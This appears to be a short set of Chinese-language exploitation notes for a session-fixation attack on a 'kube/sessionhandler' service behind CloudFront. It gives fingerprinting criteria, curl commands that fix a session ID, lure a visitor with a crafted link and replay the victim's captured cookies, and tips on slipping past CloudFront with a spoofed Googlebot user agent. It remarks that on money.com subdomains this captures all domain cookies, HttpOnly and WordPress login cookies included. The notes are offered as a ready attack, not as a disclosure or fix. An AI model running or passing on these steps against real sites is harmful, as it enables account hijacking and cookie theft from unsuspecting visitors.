## 判据
- `/kube/sessionhandler/` 对 GET 返回 400 `{"msg":"Service only supports PUT requests"}` 且响应头带 `app-version: PROD:...:SessionHandler:x.y.z`
- `/kube/sessioncachehandler/` 无 cookie GET 返回 400 `{"msg":"Encrypted Wizsid and product must be provided"}`
- `GET /?wizsid=<任意UUID>` 返回 `Set-Cookie: SID=<原值>; encwizsid=<派生密文>`

## 利用
```
W=$(uuidgen)
curl -sS -D - -o /dev/null -A "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)" \
  "https://TARGET/?wizsid=$W&c=zz$RANDOM"   # 取 encwizsid
# 投递诱饵链接 https://TARGET/?wizsid=$W
# 访客提交漏斗后：
curl -sS "https://TARGET/kube/sessioncachehandler/?encwizsid=$ENC&product=auto"   # 回放 headers.cookie
```

## 坑
- CloudFront 对非浏览器 UA 更友好：`Googlebot/2.1` + 随机 `zzq` 参数可稳过到 /kube/。
- `encwizsid` 里含 `%2B/%2F`，query 里需写成 `%252B`（双重编码）或 `%2B`（单重），两者服务端都接受。
- 浏览器零交互只发 partial PUT（slideName=Loading/Initialize/...），sessioncachehandler 对 partial 恒 204。
- `wizsid` 不能枚举：明文读 400、伪造 encwizsid 400 `Error decrypting wizsid`。
- 若 TARGET 为 money.com 子域，捕获的 Cookie 头会包含 `.money.com` 全部域 cookie（__mut/__mub/wordpress_logged_in_*），HttpOnly 也可捕获。